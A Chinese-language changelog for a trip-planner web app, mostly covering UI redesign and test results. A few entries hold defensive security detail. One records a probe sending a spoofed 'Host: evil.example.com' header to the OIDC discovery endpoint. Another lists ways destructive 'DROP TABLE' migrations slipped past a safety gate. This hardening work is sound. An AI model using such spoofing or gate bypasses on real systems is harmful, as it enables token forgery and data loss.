- 驗證：tsc ✓ · 完整 unit **3768 tests 全綠** · 真瀏覽器：weight 500 / letter-spacing -0.204px(-.012em) / divider inset left 44px、桌機視覺對齊 mockup track row。

## [2.55.100] - 2026-07-18

### Changed
- **rev2 飯店 node 給床 icon 不給號 + 停留編號跳過飯店（對齊 mockup `.row.is-hotel`）**：飯店不是「第幾站」、是當日路線起訖錨點（DESIGN.md:190）→ `.tp-rail-dot[data-hotel]` 給床 icon（`Icon name="hotel"`）+ accent 邊/字（icon 13px），且**不計入停留編號**（TimelineRail 算 stopNumbers 跳過 `deriveTypeMeta(e).label==='住宿'`）。先前對每個 entry 都 `{index+1}`（含飯店）。編號實測：`1,2,3,[床],4,5,[床],6`。
- **rev2 one-day-view — TripPage 只 render 當前 day（對齊 mockup Section 01 單日 + DAY tab 切換）**：先前是「全日捲動」（`dayNums.map` 堆所有 DaySection + scroll-spy 依 header 位置追蹤 currentDayNum）。改嚴格單日：
  - 只 render 當前 day 的 DaySection（currentDayNum 未定 → 落首日）。資料全載於 allDays cache、`switchDay` 只換指標 → 切換即時。
  - `handleSwitchDay`（DAY tab）：switchDay 換天 + 捲回頂（新 day 從頭看）；先前 `scrollToDay` 在單日模式失效（該 day header 換天當下尚未 render 進 DOM）。
  - **移除 scroll-spy effect**（scroll → `computeActiveDayIndex` 改 currentDayNum + hash）：單日無跨天捲動可追蹤；且它在「預設 render day1」時會強制 `switchDay(1)`，蓋掉 `#dayN` / `?focusDay` deep-link 的選天（實測 bug）。連帶清 `findScrollContainer` / `scrollDayRef` / `computeActiveDayIndex` / `getStableViewportH` 死碼。
  - 新增 `trip-page-one-day-view` source-lock（4）。
- 驗證：tsc ✓ · 完整 unit **3768 tests 全綠** · 真瀏覽器桌機(1512)+手機(402)：只 render 單日、DAY tab 切 DAY3/4 換天正確 + 捲回頂、`?focus=441&focusDay=4` 返回落 DAY 04、飯店床 icon + 跳號、Apple Music track row。

## [2.55.99] - 2026-07-18

### Changed
- **rev2 停留卡 Apple Music track row（對齊 owner 簽核 mockup Section 02，`docs/artifacts/2026-07-17-v3-desktop-prototype.html`）**：把停留卡的動作從「展開明細一排 icon 工具列」收進 row 上單顆 **⋯ context menu**（Apple 列表語彙：動作進 ⋯，不在列上排 icon）。⋯ 用**原生 Popover API**（top-layer 自動逃離 `.tp-rail-content` 的 overflow:hidden、light-dismiss、鍵盤 ↑↓/Home/End、`aria-haspopup`/`aria-expanded`）；menu 分組（在地圖開啟｜編輯備註/換景點/編輯景點｜重新排序/複製/移到｜刪除紅字末組）。展開明細只留資訊面（景點說明/備註 inline/備選景點），移除 `.tp-rail-actions` 工具列。
- **排序模式**：⋯「重新排序」→ `.tp-rail-body[data-sort-mode]` 顯所有列 grip、可拖（dnd-kit，drag 由 sortMode gate）+ 底部 sticky「完成排序」bar；resting 列不放常駐 grip（拖拉排序在 ⋯ 內）。
- **卡牌字級對齊 mockup**：標題 `.tp-rail-name` → `--font-size-headline`（17px 桌機 / callout 16px 手機）、副標 `.tp-rail-sub` → `--font-size-subheadline`（15px）。先前 15/11px 太小是「不像 Apple」主因。
- **F1 手機停留卡崩版修復**：手機 `@media(≤760px)` 的 `.tp-rail-item`/`.tp-rail-head` grid 殘留 v2.30.12 舊 5-col（多一個 36px icon 欄，v2.55.90「去 icon tile」只改桌機漏改手機）→ head 的 body 掉進 36px 窄軌、caret 吃 1fr → 每張停留卡內容崩成 36px、名稱截斷、meta 一字一行垂直堆疊。改用 auto-placement 統一模板（resting `24px 1fr` node|body、排序模式 `24px 24px 1fr` grip|node|body），content 36→239px、卡高 178→93px。
- **F9 桌機堆疊 L2/L3 header**：桌機第一層操作面板（從 timeline / ⋯ 進，L2 modal）只右上「✕」關閉；從另一操作 push 進來（如 編輯景點→變更景點，L3+）才左上「‹」回前頁 + 右上「✕」（對齊 mockup `layer.l2/l3`）。操作是 route-swap，靠 `navigate state.opStacked` 判層；`OperationShell showBack = !inStack || location.state.opStacked`。
- DESIGN.md 同步 Stop Card（Apple Music track row + ⋯ menu + 排序模式）+ Operation stacking（L2/L3）段。
- 鎖測更新：`timeline-rail-toolbar-pencil`（toolbar→⋯ menu + aria）、`operation-shell`（L2 ✕-only / L3 ‹+✕）、`edit-entry-page`（change-poi opStacked state）、e2e Flow 7/8（開 ⋯ menu 點動作）。tsc ✓ · **433 檔 3764 test 全綠** · e2e Flow 7/8 chromium+webkit ✓ · eslint（react-hooks）✓ · code review（correctness/a11y）+ security audit（security-clean）· 真瀏覽器桌機(1512)+手機(402)：⋯ menu 開啟/逃 overflow/8 項/排序模式/L2-L3/字級全驗，前後對比擷圖存證。

## [2.55.98] - 2026-07-18

### Changed
- **手機底部 nav → 浮動玻璃膠囊（非滿版 bar）**（owner「手機還是舊版 tab 不是新版 glass」）：`.tp-global-bottom-nav` 由滿版 sticky grid bar 改 **iOS 26 Apple Music `.ph-tabs` 浮動玻璃膠囊** — 桌機+手機共用同一玻璃膠囊（圓角 pill + `blur(20px) saturate(180%)` + rim + box-shadow），手機 fixed 置中浮於底部（`bottom:12+safe`）、不滿版（左右露出內容）。tab 改 column 窄形（62×46，label 10px=`--font-size-eyebrow`）、active = accent 實心 pill（去舊 2px top-indicator）；桌機 @≥1024 回 row layout。定位由 `AppShell .app-shell-bottom-nav`（base 置中浮動、@≥1024 置中中欄+右欄）負責。
- **操作頁手機 drill-down 隱藏底部 nav**：`OperationShell` 手機整頁不再 render `GlobalBottomNav`（比照 mockup `.dd-top` 全頁下鑽 + iOS pushed-detail 隱藏 tab bar），避免浮動膠囊壓在操作「完成」bottom bar 上。`AppShell` 加 `data-has-bottom-nav`，mobile/desktop main 的 nav padding-bottom 只在有 nav 時保留（操作頁 bottom bar 貼底、無多餘間距）。
- 鎖測：`global-bottom-nav-4tab`（grid→玻璃膠囊 pill+shadow、active pill 非 top-indicator、min-height 46）、`mockup-typography`（label 10px→`--font-size-eyebrow`）、`app-shell-snapshot`（+`data-has-bottom-nav`）。tsc ✓ · **433 檔 3760 test 全綠**。實機 QA（localhost 灌 prod 資料，402 手機 / 1320 桌機、淺深）：手機浮動玻璃膠囊 + 帳號圓圈 R + 操作 drill-down 無 nav（完成貼底）；桌機膠囊置中 x=768 + 6 條堆疊中欄詳情保留；console 無 app error；擷圖存證。

## [2.55.97] - 2026-07-18

### Changed
- **rev2 手機版做到 mockup + 桌機底部 nav 置中修正**（owner「手機版還是舊版本 和 mockup 不同」+「功能 tab 要在右邊中間欄範圍內置中」）：
  - **底部 nav 5-tab → 4-tab**（聊天/行程/地圖/收藏）：帳號/登入移出 tab slot → **手機統一 header 右上帳號圓圈**（`AccountCircle`，首字母 → `/account`；匿名 → `/login`），桌機維持 sidebar 左下 chip。對齊 mockup「4 格：帳號移到 titlebar 右上」。grid `repeat(5,1fr)`→`repeat(4,1fr)`。
  - **`AccountCircle`**（新元件，連 `useCurrentUser`）：30px accent 圓圈（mockup `.ph-avatar`）；桌機 CSS 隱藏（帳號在 sidebar chip）。掛進 4 根頁 header：ChatPage / TripsListPage(我的行程) / PoiFavoritesPage 的 `<TitleBar account>`；GlobalMapPage 全屏無 titlebar → 浮動右上。
  - **手機操作頁 drill-down 共用 `‹`/`✕` header**：`OperationShell` 兩形態（桌機右欄 panel + 手機全頁）**統一用 `StackPanelHeader`**（`.dd-top` = `‹` 前一頁 / `✕` 整個關閉，iOS Apple One），取代手機原本 TitleBar 單 `‹`。`TripStackLayout` 手機支也注入 `closeStack` 讓 `✕` 可用。完成鈕一律 children bottom-bar。
  - **桌機底部玻璃膠囊 nav 置中**：`(100vw+sidebar)/4`（偏 sidebar+中欄）→ **`(100vw+sidebar)/2`**（中欄+右欄內容區正中，實測 x=768）。
  - 鎖測：`global-bottom-nav-5tab`→`global-bottom-nav-4tab`（4 tab + 無帳號/登入 tab + grid 4）；`operation-shell`/`edit-entry`/`entry-action`/`mockup-typography` 由 TitleBar chrome → StackPanelHeader（back label 返回上一層、confirm 走 bottom bar）。tsc ✓ · **432 檔 3755 test 全綠**。實機 QA（dev 402 手機 / 1320 桌機，mock auth）：手機 4-tab + 帳號圓圈 R + 操作 `‹`/`✕` drill-down；桌機 nav 置中 + 帳號圓圈桌機隱藏 + sidebar chip 保留、擷圖存證。
- **DESIGN.md 同步手機 IA**（4-tab + header 帳號圓圈 + 操作 drill-down 共用 header）。

## [2.55.96] - 2026-07-18

### Added
- **V3 rev2 右欄堆疊面板：6 條操作流程全接**（owner「一次到位：6 條全接」）— #10 架構級收尾。桌機（≥1024）操作頁（加景點 / 新增 / 複製移動 / 換景點 / 編輯景點 / 編輯行程）由「navigate 走整頁、炸掉整個 shell」改為 **右欄 bare panel 疊在中欄行程詳情上**（`‹` 前一頁 / `✕` 整個關閉），中欄詳情 context 全程保留；手機維持整頁 drill-down（**零行為變更**）。
  - **`SheetStackContext`**（`inStack` / `closeStack`）+ **`TripStackLayout`**（pathless layout route，掛 `TripLayout` 下、包住 6 條操作路由）：桌機 render 三欄 host（sidebar｜`<TripPage noShell>` 中欄詳情｜右欄 sheet = `<Outlet>`）；操作間切換（加景點→換景點）host 不 unmount → 中欄保留、只右欄換。手機 passthrough `<Outlet>`（`useMediaQuery('(min-width:1024px)')` 判定）。
  - **`OperationShell`** 雙形態外殼取代各頁 hardcode 的 `<AppShell>+<TitleBar>`：整頁模式 render `AppShell+TitleBar`（既有行為）、stack 模式 render `StackPanelHeader+內容`（bare panel、由 host 保留中欄）。children / shellClassName / scopedStyles 兩形態共用 → 每頁轉換僅換外殼、1000+ 行內部邏輯零改動。
  - **`StackPanelHeader`** 加 sticky top glass（比照 TitleBar），`title` 放寬 `ReactNode`。
  - **`.tp-page-bottom-bar`** 在 `.app-shell-sheet` 內由整頁 `position:fixed(left:240)` → `sticky` → 收進 panel 寬度（否則橫跨中欄）。
  - route restructure：6 條操作路由包進 `<Route element={<TripStackLayout>}>`（**URL 不變、deep-link 不破**）。
  - 鎖測：新增 `operation-shell` 契約測（stack / 整頁雙形態 + `‹`/`✕` callback）；`change-poi-titlebar-action-removed` / `mockup-typography-compliance` source-lock 由 `<TitleBar>` → `<OperationShell>`。tsc ✓ · **431 檔 3749 test 全綠**。實機 QA（dev 1320，mock auth lean.lean@gmail.com）6 條流程桌機皆右欄堆疊（中欄詳情保留、`StackPanelHeader` `‹`/`✕`、bottom bar 收進 panel）、手機維持整頁；擷圖存證。
  - **/review 三審修**（code-reviewer APPROVE + adversarial + test-engineer）：修 (1) 桌機 stack 模式中欄 `<TripPage>` 與右欄操作頁各掛一個 `ToastContainer` → 每則 toast 畫兩次 + `aria-live` 重複朗讀 → `ToastContainer` 加 module-level 單例守衛（只 primary render，卸載接手）；(2) a11y — 面板開啟時焦點移進面板容器（`tabIndex=-1` + 不搶 child autofocus）、`StackPanelHeader` title 補 `role=heading aria-level=2`（stack 模式原為無語意 `<span>`）、sticky header z-index 3→10 給子元素 headroom；(3) `closeStack` 改 `replace:true`（✕ 關閉後瀏覽器上一頁不再叫回面板）。新增 `trip-stack-layout` 測（桌機/手機 fork + closeStack + invalid guard + 巢狀路由解析）、`operation-shell` 補 actions 抑制/title/focus 斷言、axe 補 `OperationShell`+`StackPanelHeader`、`change-poi` regex 硬化。e2e：桌機（chromium 1280）add-stop 改 stack panel → 3 個鎖 titlebar-confirm/返回前頁 的 e2e 改抓 bottom bar `add-stop-confirm` + `‹`「返回上一層」（`.or()` 相容手機整頁），本地 chromium 實跑 3/3 綠。
  - **已知後續 polish（不影響功能，已於 code 註記接受）**：進操作的一次性 shell swap（`/trips?selected=` → `/trip/:id/*`，中欄 `TripPage` re-mount）非 seamless；跨 1024px 邊界（旋轉/縮放）會 remount 操作頁 → 未存檔表單 state 丟（多數頁 autosave 兜底）；真·多層 z-stack 深度卡目前為單面板 + `‹`/`✕` 皆回詳情（未接 `navigate(-1)` 多層 pop，避 external-referrer footgun）。
- **rev2 icon 長尾 → Cupertino SF outline** — 44 個 chrome/action icon（plus/trash/check/pencil/search/chevrons/gear/send/copy/x-circle/download/upload/filter/target/swap/layers/maximize/minimize/info/warning…）由 Material 實心改 SF thin outline，對齊 Flutter CupertinoIcons（跨 web+mobile 一致）；content/data glyph（天氣/交通/POI 類別/食宿/自然）刻意留實心（地圖 marker / 分類徽章小尺寸可讀性佳、Flutter 同樣 filled）。自動從 `ICONS` map 生成 gallery，light+dark 雙主題逐一目視 44 個 outline 無破圖、stroke 走 `currentColor` 主題自適應。

## [2.55.95] - 2026-07-18

### Changed
- **V3 rev2 桌機 shell 核心：sidebar → 我的行程清單 + primary nav → 底部浮動玻璃膠囊** — owner「rev2 shell 要做」。承 v2.55.94 三欄 grid：
  - **`DesktopSidebar`**：primary nav（聊天/行程/地圖/收藏）移除 → **「我的行程」清單**（`useMyTrips` 注入 `/api/trips?all=1`，module-cached + `tp-trips-updated` 失效；active trip 由 URL 推導 `/trips?selected=` 或 `/trip/:id`）+ loading skeleton + 空態；帳號 chip 維持左下。
  - **`GlobalBottomNav` @≥1024**：由 `display:none` → **底部浮動玻璃膠囊**（`AppShell .app-shell-bottom-nav` fixed `left:calc((100vw+sidebar)/4)` 置中 sidebar+中欄、不隨捲動隱藏；row tabs + glass pill + 去 mobile top-indicator + 隱藏帳號 tab）。primary nav 由 sidebar 移膠囊，桌機不再重複。
  - 鎖測改版：`desktop-sidebar(.test/-visual/-connected)` nav → trip-list；`explore-titlebar`/`audit` source-lock 由 DesktopSidebar → GlobalBottomNav；`developer-app-new-page` mock `useMyTrips`。tsc ✓ · 429 檔 3743 test 全綠。實機 QA（dev 1440，mock auth lean.lean@gmail.com）淺/深：sidebar 6 trips 清單 + active highlight、底部膠囊 4 tab、帳號 chip、無重複 nav。
- **DESIGN.md 同步 rev2 shell IA**（Unified App Shell / Responsive Model / Desktop Sidebar 段落）。
- **mockup**：桌機三欄 day 膠囊整合（原型）+ 手機全頁 drill-down frame（共用 `‹` 前一頁 / `✕` 整個關閉 header，owner Image #4/#5）。

## [2.55.94] - 2026-07-17

### Changed
- **V3 rev2 桌機三欄 grid → `216px 1fr 1fr`** — owner 2026-07-17「rev2 shell 要做」第一步。`--grid-3pane-desktop` 由 `240px 1fr min(780px, 40vw)` → **`216px 1fr 1fr`**（sidebar 240→216、右欄地圖由 capped 40vw/780 → 與中欄行程等寬 1fr，對齊 rev2 mockup 三欄等比）；`--grid-2pane-desktop`/`--sidebar-width-desktop` 同步 216。純 token；AppShell 結構/slot/scroll/testid 不變。實機 QA（dev 1440）3-pane 實測 `216px 606.5px 606.5px`、day 膠囊 + route rail 中欄渲染正常。`tokens-grid-layout` 鎖測同步更新。429 檔 3767 unit ✓。**rev2 shell 後續分批**：sidebar 主 nav → 我的行程清單、primary nav 移底部浮動玻璃膠囊 tab（兩者互鎖須同 PR）、右欄堆疊面板、DESIGN.md 同步。

## [2.55.93] - 2026-07-17

### Changed
- **V3 day 膠囊：實心 accent thumb → 淡 tonal pill + 單行 DAY N（去日期副標）** — owner 2026-07-17 sign-off。承 v2.55.92 玻璃膠囊，active DAY 由 accent 實心 thumb 改 **淡 tonal pill**（`color-mix(--day-color/accent 14%)` 底 + accent 字；per-day 色供地圖 polyline 對應、行程頁無 `--day-color` 落單一 accent）；`MapDayTab` 去 `dateLabel` prop + 日期 span → **單行只留 eyebrow「DAY N」**（去前導零；字級維持真實 app eyebrow 10px，符 owner「不改字級」）。`DayNav`/`MapPage` 同步去 `dateLabel` 傳入 + `DAY N` 去前導零；移除 `.tp-map-day-tab-date` CSS rule + dead `formatPillLabel` util。鎖測同步（`day-nav-eyebrow` 無前導零/無 date element、`map-day-tab` 去 dateLabel、`map-page-day-query`/`overview-runtime`/e2e `DAY 0N→DAY N`）。tsc ✓ · 430 檔 3770 unit 全綠 · 實機 QA（dev 5173）DayNav 淺/深單色 pill、地圖頁 per-day 色 pill、單行無日期皆正確、比對 mockup 一致。**地圖/行程 toggle 仍留後續 PR**（同 v2.55.92，與 shell 耦合）。SoT：`docs/design-sessions/2026-07-17-v3-day-map-glass-capsule.html`（本 PR 另含桌機三欄 day 膠囊整合、手機統一 header 帳號圓圈、Liquid Glass、HIG 字級稽核）。

## [2.55.92] - 2026-07-17

### Changed
- **V3 rev2 day 切換器：底線 strip → glass 滑動膠囊（桌機 timeline + 地圖頁共用）** — owner 2026-07-17 tweak。`.tp-map-day-tabs`（`DayNav` 行程頁 + `MapPage` 地圖頁共用）由扁平底線 strip 改圓角**玻璃膠囊**（`backdrop-filter` blur + `width:fit-content` pill，內容從後流過＝真玻璃）；active DAY 由 `border-bottom` 底線改 **accent 實心 thumb**（per-day `--day-color` 仍可覆蓋 thumb 底色）。純 CSS restyle，`DayNav`/`MapDayTab` 結構/testid/`onClick`/scroll 全不變。430 檔 / 3768 unit 全綠；實機 QA（dev 5173）桌機+手機膠囊渲染正確、sticky 佈局不破。**地圖/行程 toggle（地圖+天、點了切 tab）** 因桌機三欄「點地圖＝聚焦右欄 or 開全頁」行為未定 + 與 shell 耦合，留後續 PR。SoT：owner glass 膠囊 tweak（`docs/design-sessions/2026-07-17-v3-day-map-glass-capsule.html`）。

## [2.55.91] - 2026-07-17

### Changed
- **V3 rev2 day-header：大褐卡 → 細 day label（桌機 timeline）** — rev2 中欄無大 day 卡；`.tp-hero` 去 `--color-accent` 實心底 + 去大 hero title（desktop 28→18px、base date 17px），改「eyebrow(DAY xx) accent + date + muted meta」的細 label。DaySection render 不變（純 restyle）。同步更新 `mockup-typography-compliance` 鎖測（`.tp-hero-title` desktop 28→18px，對齊 rev2）。430 檔 / 3768 unit 全綠；實機 QA（dev 5173）細 label 渲染正確、配 PR D route rail 整體清爽。SoT：rev2 mockup `2026-07-15-v3-three-col-bottom-tab.html` 中欄 `.section` header。

## [2.55.90] - 2026-07-17

### Changed
- **V3 rev2 中欄 route rail（桌機 timeline）** — timeline 對齊 rev2 三欄結論的中欄「旅遊路線軌」：`.tp-rail-body::before` 連續**中性 dashed 軌線**串接 hollow 編號 node（呼應右欄地圖 dashed polyline，同一路線兩視圖），node 維持 hollow（now/選中才 accent 實心）；`.tp-rail-item` 由獨立圓角卡改 **flush 列**（透明底 + hairline，讓軌線透出）；**去類型 icon tile**（grid 5→4 col，node 為唯一 leading 元素，類型走 sub-line label）。testid / 互動（grip 拖拉、時間 chip、車程 pill、展開明細）全留。verify：tsc(src+functions) + 430 檔 / 3768 unit + chromium e2e（含 rail flows 6/7/8）全綠；實機 QA（dev 5173，沖繩行程）路線軌渲染正確。SoT：rev2 mockup `docs/design-sessions/2026-07-15-v3-three-col-bottom-tab.html` 中欄 route rail。

### Added
- **V3 桌機 rev2 可點選原型** — `docs/artifacts/2026-07-17-v3-desktop-prototype.html`（發布為 claude.ai Artifact）：三欄（sidebar 選行程 ｜ 中欄路線軌 ｜ 右欄地圖 + 堆疊操作面板 L2/L3/L4）+ 底部浮動玻璃 tab + 帳號左下 chip，含可運作的**外觀 淺/深切換**（V3 暖白 light palette）供就地驗證淺色。**rev2 取代 rev1（apple-music-desktop）為 canonical 桌機設計**。

## [2.55.89] - 2026-07-17

### Changed
- **V3 改版 Phase 2 + 3（桌機 React）：卡片 neutral surface + 行程頁去封面 + 地圖 zoom 12/16** — 承 Phase 1（三色收斂）。**Phase 2**：timeline stop 卡 / 探索卡 / AddPoiFavorite 摘要的 `--tone-subtle` 從柔褐 tint 改中性 `secondary`/`tertiary`（design.md §2.3「所有卡同一 system surface」），`--tone`/`-deep` 保留柔褐供 dot/數字/icon glyph 承載 accent；CategoryPicker / EditableCategoryChip / explore-subtab 是 selector chip、選中態保留 accent 不動。**Phase 3**：行程一覽 `.tp-trip-card-cover` 封面移除（design.md「行程頁不用封面」）+ 卡身中性化（destination 三色退場）；地圖 `useGoogleMap` 預設 zoom 11→**12**（每日行程固定預設）、`useMapViewport` 明確聚焦 POI（detail/marker 點擊）15→**16**（design.md §7）。3768 unit + tokens-layer e2e 全過。**驗證**：本地真瀏覽器 /qa（mock auth Ray）截 timeline neutral 卡 before/after；行程一覽 grid 去封面因 localhost SPA 選取黏著未截到 grid 視覺，改 code 層驗證（cover div 移除、無測試斷言、tsc+test 綠）。**剩餘**：單層 DAY selector 的「地圖/行程」前導頁切 toggle（現為單列 DAY tabs、sidebar 已常駐）留後續。SoT：design.md §2/§6/§7。

## [2.55.88] - 2026-07-17

### Changed
- **V3 Apple Music 改版 Phase 1（桌機 React）：語意三色退場 + dark 中性化** — 承 2026-07-15 拍板的改版第一階段（色彩地基）。語意分類三色（sage 交通 / 玫瑰粉 收藏·活動）在 `css/tokens.css` **收斂成單一柔褐 accent**：`--color-accent-2/-3` 的值統一成 `--color-accent`（light + dark），消費者的 `data-tone` / `--tone-*` plumbing 完全不變、自動全站退掉彩虹（timeline / 探索 / 收藏 / 聊天 avatar / 帳號分區 / 行程一覽 destination tone 一次到位）。dark mode 從暖褐色階（`#1A140F` 系）換成 design.md 的**中性深灰**（`#121214` / `#1C1C1E` / `#2C2C2E` / outline `#3A3A3C`~`#545458`，accent 維持 `#CBA06E`）。3768 unit 全過（三色測試斷言 `data-tone` 屬性而非色值，不受收斂影響）。**後續 Phase**：卡片改 neutral surface（此版仍柔褐 tint，先退多色）、行程頁去封面、桌機常駐 sidebar、單層 DAY selector。SoT：`trip-planner.flutter/docs/discovery/design.md` §2 + 桌機 mockup `2026-07-15-v3-apple-music-desktop.html`；DESIGN.md 加 V3 遷移註記，舊三色表逐 Phase 改寫。

## [2.55.87] - 2026-07-17

### Changed
- **`PUBLIC_ORIGIN` 顯式聲明於 `wrangler.toml` `[env.production.vars]`** — 承 v2.55.86 `getPublicOrigin` 加固後的收尾：把 OIDC issuer / email 驗證 / 邀請連結的 trust anchor 從「靠 canonical fallback 或 CF dashboard 慣例」變成 version-controlled 顯式聲明，與 `ENVIRONMENT` 同一機制（CF Pages 對本專案確實讀 `env.production` 區塊 —— 見 D1 binding 亦須在此明示）。設定後 `getPublicOrigin` 走 `PUBLIC_ORIGIN` 分支、不再落到 canonical fallback；#1057 的 fallback 保留為 defense-in-depth。preview **刻意不設** —— 每個 preview 有自己的子網域，靠 request-origin 才正確。

## [2.55.86] - 2026-07-17

### Changed
- **`getPublicOrigin()` 在 production 下絕不從 request Host 推導 trust anchor** — 承 v2.55.85 收斂 issuer 後的加固：OIDC issuer / email 驗證連結 / 邀請連結全走 `getPublicOrigin`，是 trust anchor，不該隱性依賴「CF Pages edge 會 normalise Host」這個沒寫進 code 的假設。`PUBLIC_ORIGIN` 未設時，production 改回標準常數 `CANONICAL_PROD_ORIGIN`（`https://trip-planner-dby.pages.dev`）並 `console.warn`，而非 `new URL(request.url).origin`；dev/preview 維持 request-origin 彈性。線上探針實測（#1056 部署後對 discovery endpoint 送 `Host: evil.example.com` 被 CF 邊緣擋掉、`X-Forwarded-Host` 被 `new URL(request.url)` 忽略）證明 prod 的 request-origin 已 = 標準 origin，故此改對現況零行為變化，只是把隱性信任變顯性、未設時可見。`tests/api/oauth-id-token.test.ts` 補 5 條行為測試鎖 prod invariant（spoofed Host 下 issuer 不漂移、dev/preview 保留彈性）。
- **為何不直接 fail-closed（prod 缺 PUBLIC_ORIGIN 就 throw）** — 無法從 repo / wrangler OAuth session 驗證 prod 到底有沒有設 PUBLIC_ORIGIN（CF dashboard out-of-band var，`wrangler.toml` 只宣告 `ENVIRONMENT`）；若實際沒設，throw 會當場讓 prod 的 `/api/oauth/*` + email/邀請連結全 500。canonical fallback 是不需知道該狀態、也絕不 500 的安全設計。剩「把 PUBLIC_ORIGIN 顯式設進 CF dashboard」屬部署設定，非本 PR。此加固由 #1056 的 Codex adversarial review 挖出。

## [2.55.85] - 2026-07-17

### Fixed
- **id_token 的 `iss` 與 discovery doc 宣告的 `issuer` 從 V2-P5 起就不一致，任何照規範驗 `iss` 的 client 都會把合法 token 判為無效** — `openid-configuration.ts` 宣告 `<origin>/api/oauth`（線上實測 `"issuer": "https://trip-planner-dby.pages.dev/api/oauth"`），但 `_id_token.ts:52` 簽的是 `getPublicOrigin(env, request)` = `<origin>`，少了 `/api/oauth` 後綴。OIDC Core 3.1.3.7 #2 要求兩者逐字元相同。後綴不可省的理由是 OIDC Discovery §4：doc 必須位於 `{issuer}/.well-known/openid-configuration`，而我們的 doc 就掛在 `/api/oauth/` 底下（根路徑 `/.well-known/openid-configuration` 回的是 SPA HTML），所以正解是補後綴而非拔掉。諷刺的是 `openid-configuration.ts` 檔頭的註解早就寫明「Risk：要 cross-check 此 doc 跟實作是否同步」，卻只列了 scope/grant_types/response_types，漏了 issuer 自己。
- **之所以兩個月沒人踩到** — 四重遮蔽疊在一起。(1) `oauth-token.test.ts:537` 的 `expect(claims.iss).toBe('https://x.com')` **把錯的值固化成期望值**，等於有一條測試在替 drift 背書；(2) `issueIdToken` 本身沒有直接測試，沒有任何地方拿 discovery 的輸出跟 `iss` 對照（本次補上 `tests/api/oauth-id-token.test.ts`，直接比對兩者字串相等）；(3) JWKS 仍是 V2-P1 空 stub，線上實測 `{"keys": []}`，id_token 實際上簽不出來；(4) 唯一的 client（Flutter app）預設不啟用 OAuth（CI 建置無 `--dart-define=TRIPLINE_OAUTH_CLIENT_ID`）。
- **discovery doc 的 issuer 一直信任 attacker-spoofable 的 Host header** — v2.33.59 round 13 把 5 個 callsite 從 `new URL(request.url).origin` 遷到 `getPublicOrigin`（PUBLIC_ORIGIN 優先），理由正是「id_token iss 是 OIDC trust anchor — 必須穩定且不可 attacker-spoofable」，但那張清單漏了 discovery doc 本身，它到本次為止都還在直接讀 request origin。現已一併收斂，`round-13-server-residuals.test.ts` 補上對應 guard。

### Changed
- `_utils.ts` 新增 `getOidcIssuer(env, request)` 作為 issuer 的單一真相，discovery doc 與 `_id_token.ts` 共用。兩邊各自組字串正是本次 drift 的成因 —— 光補後綴會再 drift 一次（且 discovery 用 `url.origin`、id_token 用 `getPublicOrigin`，一旦 `PUBLIC_ORIGIN` 設定值與 request origin 不同就又會分岔）。收斂後既有的 `oidc-discovery.test.ts` 也自動成為 id_token 那側的守門員：實測拿掉後綴會讓兩份測試共 6 條同時變紅。

## [2.55.84] - 2026-07-17

### Fixed
- **POI category 顯示補 16 種中文細類 label** — 盤點 prod 全 343 個 POI 後，`pois.category` 裡有 16 種 Google `primaryType` 值原本未收錄於 `GOOGLE_PRIMARY_TYPE_LABELS`，走 `humanizePrimaryType` 顯示英文（`Noodle shop` / `Ferry service` / `Tonkatsu restaurant`…）。補上繁中對照：豬排 / 燒肉 / 麵店 / 日式咖哩 / 觀景點 / 城堡 / 島嶼 / 觀光景點 / 停車場 / 渡輪 / 鐵路 / 交通服務 / 運動場所 / 旅行社 / 服務據點 / 辦公室。接續前一次「143 筆空 category 用 Google Places primaryType 回填」的顯示收尾。`poi-category.test.ts` 加斷言鎖住 16 個 label + 「補回後不再落英文」的迴圈驗證。

## [2.55.83] - 2026-07-16

### Fixed
- **D1 migration 安全 gate 從導入至今在 CI 裡從未擋下任何東西** — 2026-05-04 的 0047 incident（`DROP TABLE trips` 觸發 ON DELETE CASCADE，砍光全 prod 的 trip_days / entries / pois / destinations / docs）之後建立了 `scripts/check-migration-safety.sh`，但它在 CI 裡是死的：`actions/checkout` 預設 `fetch-depth: 1` → `origin/master~1` 解不開 → `git diff` fatal → 被 `2>/dev/null || true` 吞掉 → 每個 migration 都被歸類成 historical → warn-only → exit 0。鐵證是 CI run **29093424704**（#1017 新增 migration 0085 那次），它印出「NEW/modified migrations vs origin/master~1: 0」，正確答案是 1。gate 印綠燈印了兩個月。
- **「哪些 migration 是新的」改問 D1，不再拿 git 推測** — git 不知道 prod 套用到哪，實測出三條洗白路徑（皆同源）：被 exit 1 擋下的 migration 仍留在 master，之後任何動到 `migrations/` 的 commit 都會讓它降級成 pre-existing WARN 然後被下一個 PR 一起套用；`git mv` 換個編號（`--diff-filter=AM` 濾掉 rename）也會；一次推多個 commit 也會。新增 `scripts/d1-pending-migrations.js`（只吃 `wrangler d1 execute --json` 的輸出，無網路、可 unit test）算出 pending 清單餵給 `--pending`。`d1_migrations` 不在乎 git 怎麼動：沒套用過就是要檢查。
- **gate 的 SQL 比對修正 13 種合法繞過** — CASCADE 偵測的字元類 `[a-z_]+` 不含數字，真實 corpus 的 `trip_docs_v2`（`0019_normalize_docs.sql:5` 建表、`:16` 掛 CASCADE child）被截成 `trip_docs_v` —— 一張不存在的表，gate 一直在保護幽靈。DROP 偵測則是逐行 + 大小寫敏感 + 只認裸識別字，引號 / 中括號 / 反引號 / 小寫 / `main.` 前綴 / 分號換行 / 結尾無分號全部放行（皆在 sqlite3 3.51.0 實跑確認 CASCADE 真的會觸發）。`_backup_` 安全標記是整檔 grep，一句「`-- no _backup_trips needed`」的註解就能替 `DROP TABLE trips` 背書。改為抽出 `sql_statements()` 讓兩側共用同一份正規化（剝註解 / 去引號 / 小寫 / 依 `;` 切敘述），並要求真的存在 `CREATE TABLE _backup_x AS SELECT` 動作。
- **`daily-report.js` 的連結檢查從 v2.33.50 起一天都沒跑成過** — `daily-report.yml` 的 env 從未傳 `TRIPLINE_API_CLIENT_ID` / `SECRET`，而 `.env.local` 是 gitignored、runner 上不存在，所以 `getTriplineToken()` 每次都拋。舊 code 把失敗 catch 成 `[]`，`linksHtml` 再把 `data.length === 0` render 成綠色「全部連結正常」。改為往上拋（`val(6)` → null → `failedHtml()`）並補上 secrets 讓檢查真的執行。
- **`scripts/init-local-db.js` 五處吞錯** — 每一步都是 catch-and-continue，結尾無條件印「✅ Local DB ready!」exit 0。實測：整份 restore 全掛（9 張表全部匯入失敗）仍回報成功，Step 3「Verifying」還親口報了 `pois: 0 rows`。改為收集 `failures[]` → exit 1；錯誤訊息不再截 80 字（`err.message` 開頭是「Command failed: npx wrangler …」，真正原因在 `err.stderr`，截 80 字剛好切掉）。
